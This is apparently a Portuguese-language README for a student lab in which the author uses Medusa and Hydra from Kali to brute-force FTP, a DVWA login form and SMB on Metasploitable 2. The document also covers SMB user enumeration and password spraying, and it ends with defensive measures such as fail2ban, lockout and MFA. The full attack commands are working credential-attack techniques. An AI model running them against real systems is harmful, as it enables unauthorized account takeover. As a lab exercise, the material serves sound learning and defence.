# Força bruta com Medusa no Kali Linux

Esse repositório é o que sobrou de um desafio da DIO onde eu montei um laboratório pra entender, na prática, como funcionam ataques de força bruta. Testei três cenários: FTP, um formulário de login web (DVWA) e SMB.

A ideia nunca foi "aprender a invadir", e sim entender como esses ataques acontecem pra saber do que me defender depois. Toda a parte de mitigação tá no final, que pra mim foi a parte mais útil.

## Antes de tudo: isso é laboratório

Tudo aqui rodou numa rede isolada no VirtualBox (host-only), contra máquinas feitas de propósito pra serem vulneráveis — Metasploitable 2 e DVWA. São minhas, estão sob meu controle e não têm acesso à internet nem à minha rede de casa.

Rodar força bruta contra sistema que não é seu, sem autorização por escrito, é crime. No Brasil isso cai na Lei 12.737/2012 (a "Lei Carolina Dieckmann") e esbarra na LGPD. Então: isso aqui é pra estudar, em ambiente seu e autorizado. Só.

## Como o lab tá montado

Duas VMs no VirtualBox, as duas na mesma "rede interna":

```
VirtualBox (host-only) — rede 10.0.0.0/24

   Kali Linux  (atacante)  ───►  Metasploitable 2 + DVWA  (alvo)
   10.0.0.10                     10.0.0.20
   medusa, nmap, enum4linux      FTP / HTTP / SMB
```

- **Kali Linux** — a máquina de onde eu ataco. Já vem com `medusa`, `nmap`, `enum4linux`, `hydra`.
- **Metasploitable 2** — o alvo. Tem vsftpd (FTP), Samba (SMB) e Apache rodando, tudo velho e furado de propósito.
- **DVWA** — vem embutido no Metasploitable (`http://10.0.0.20/dvwa`). É onde testei o ataque em formulário web.

Usei host-only porque isola tudo da internet. Nenhum pacote de ataque vaza pra fora. Se você for brincar com esse tipo de coisa, faça assim também.

## Montando o ambiente

No VirtualBox eu importei as duas VMs (a imagem oficial do Kali e o Metasploitable 2) e, em cada uma, deixei o Adaptador 1 como **Rede interna** (ou Host-only) com o mesmo nome de rede.

Pra confirmar que as duas se enxergavam:

```bash
# descobrir o IP do alvo
nmap -sn 10.0.0.0/24
ping -c 3 10.0.0.20
```

Depois dei uma olhada no que estava aberto no alvo:

```bash
nmap -sV -p 21,139,445,80 10.0.0.20
```

O que apareceu (resumido):

```
21/tcp  open  ftp          vsftpd 2.3.4
80/tcp  open  http         Apache httpd 2.2.8
139/tcp open  netbios-ssn  Samba smbd 3.X
445/tcp open  netbios-ssn  Samba smbd 3.X
```

## Sobre o Medusa

O Medusa é um brute-forcer de login — paralelo, modular e rápido. As flags que mais usei:

- `-h` — host alvo (ou `-H` pra um arquivo com vários)
- `-u` / `-U` — usuário único / arquivo de usuários
- `-p` / `-P` — senha única / wordlist de senhas
- `-M` — o módulo do serviço (`ftp`, `web-form`, `smbnt`, `ssh`...)
- `-t` — quantas threads em paralelo
- `-f` — para no primeiro par válido
- `-O` — arquivo de log da saída
- `-e ns` — também testa senha vazia e senha igual ao usuário

Pra ver todos os módulos: `medusa -d`.

## Cenário 1 — FTP

O alvo aqui é o vsftpd na porta 21. Foi o mais direto dos três:

```bash
medusa -h 10.0.0.20 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M ftp \
       -t 4 -f \
       -O logs/ftp_resultado.log
```

Quando acha uma credencial, aparece uma linha com `[SUCCESS]`:

```
ACCOUNT FOUND: [ftp] Host: 10.0.0.20 User: msfadmin Password: msfadmin [SUCCESS]
```

Pra confirmar que não era falso positivo, loguei no braço:

```bash
ftp 10.0.0.20
# usuário: msfadmin / senha: msfadmin
```

Script: [`scripts/ataque_ftp.sh`](scripts/ataque_ftp.sh)

## Cenário 2 — Formulário web (DVWA)

Esse deu mais trabalho. O DVWA tem uma página de brute force, e aqui usei o módulo `web-form` do Medusa.

Antes de rodar: logar no DVWA (`admin` / `password`), botar o **DVWA Security** em `low` e pegar o cookie de sessão (`PHPSESSID`) — dá pra ver no DevTools do navegador, em Application → Cookies.

```bash
medusa -h 10.0.0.20 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
       -m FORM-DATA:"GET?username=^USER^&password=^PASS^&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect" \
       -m HEADER:"Cookie: PHPSESSID=<seu_cookie>; security=low" \
       -t 2 \
       -O logs/dvwa_resultado.log
```

Duas coisas que me confundiram no começo:

- `^USER^` e `^PASS^` são onde o Medusa encaixa cada entrada das wordlists.
- O `DENY-SIGNAL` é o texto que a página mostra **quando o login falha**. O Medusa trata como sucesso toda tentativa que *não* devolver esse texto — então acertar essa string é o que faz o ataque funcionar.

Pra formulário, às vezes o Hydra é mais fácil de montar:

```bash
hydra -L wordlists/users.txt -P wordlists/passwords.txt 10.0.0.20 \
  http-get-form "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<cookie>; security=low"
```

Script: [`scripts/ataque_dvwa.sh`](scripts/ataque_dvwa.sh)

## Cenário 3 — Password spraying no SMB

Password spraying é a ideia inversa do brute force comum: em vez de tentar mil senhas num usuário (e travar a conta), você testa uma ou duas senhas bem comuns contra muitos usuários. Faz menos barulho e evita bloqueio.

Primeiro enumerei os usuários do SMB:

```bash
enum4linux -U 10.0.0.20

# ou pelo nmap:
nmap --script smb-enum-users -p 445 10.0.0.20
```

Joguei os usuários que apareceram no `wordlists/users.txt` e aí sim rodei o spray com uma senha comum só:

```bash
medusa -h 10.0.0.20 \
       -U wordlists/users.txt \
       -p "Password123" \
       -M smbnt \
       -t 1 \
       -O logs/smb_resultado.log
```

Reparei que num spraying "de verdade" se usa `-t 1` e um intervalo entre as rodadas, justamente pra não disparar bloqueio nem alerta.

Script: [`scripts/ataque_smb.sh`](scripts/ataque_smb.sh)

## O que eu tiraria disso pra me defender

Essa foi a parte que mais me interessou. Pra cada coisa que funcionou como ataque, tem uma defesa bem direta:

- **Senha fraca ou padrão** (tipo `msfadmin/msfadmin`) — política de senha forte e nunca deixar credencial default de pé. Foi o que abriu o FTP na primeira tentativa.
- **Tentativa ilimitada** — lockout de conta depois de N erros, e `fail2ban` pra FTP/SSH/SMB.
- **Brute force em web** — CAPTCHA, rate limiting, MFA, e atraso progressivo entre tentativas.
- **Enumeração de usuário** — mensagem de erro genérica ("credenciais inválidas"), sem contar se o que errou foi o usuário ou a senha.
- **Password spraying** — MFA obrigatório e monitorar logins de várias contas vindo do mesmo IP.
- **Serviço velho exposto** — desligar o que é legado (vsftpd 2.3.4, Samba antigo) e segmentar a rede.
- **Falta de log** — centralizar logs e ter alerta de autenticação estranha.

Um exemplo de `fail2ban` pra FTP (`/etc/fail2ban/jail.local`):

```ini
[vsftpd]
enabled  = true
maxretry = 3
bantime  = 1h
```

E, no geral, MFA (TOTP com Google Authenticator / Authy) em qualquer login que importe.

## O que tem no repositório

```
desafio-medusa-bruteforce/
├── README.md
├── wordlists/
│   ├── users.txt            # usuários candidatos
│   └── passwords.txt        # wordlist de senhas
├── scripts/
│   ├── ataque_ftp.sh        # brute force no FTP
│   ├── ataque_dvwa.sh       # brute force no formulário do DVWA
│   ├── ataque_smb.sh        # password spraying no SMB
│   └── enumeracao.sh        # recon com nmap + enum4linux
├── configs/
│   └── setup-lab.md         # passo a passo da montagem do lab
└── images/                  # prints das evidências
```

## Referências

- [Kali Linux](https://www.kali.org/)
- [DVWA](https://github.com/digininja/DVWA)
- [Medusa](https://github.com/jmk-foofus/medusa)
- [Nmap — manual](https://nmap.org/book/man.html)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)

## No fim das contas

O que ficou claro é o quanto senha fraca e serviço mal configurado deixam uma máquina trivial de entrar — o FTP caiu na primeira wordlist. O Medusa deu conta dos três cenários tranquilo. Mas o aprendizado que eu levo não é o ataque em si, e sim enxergar a superfície de ataque pra conseguir fechá-la depois.

Feito como parte da formação da [DIO](https://www.dio.me/).
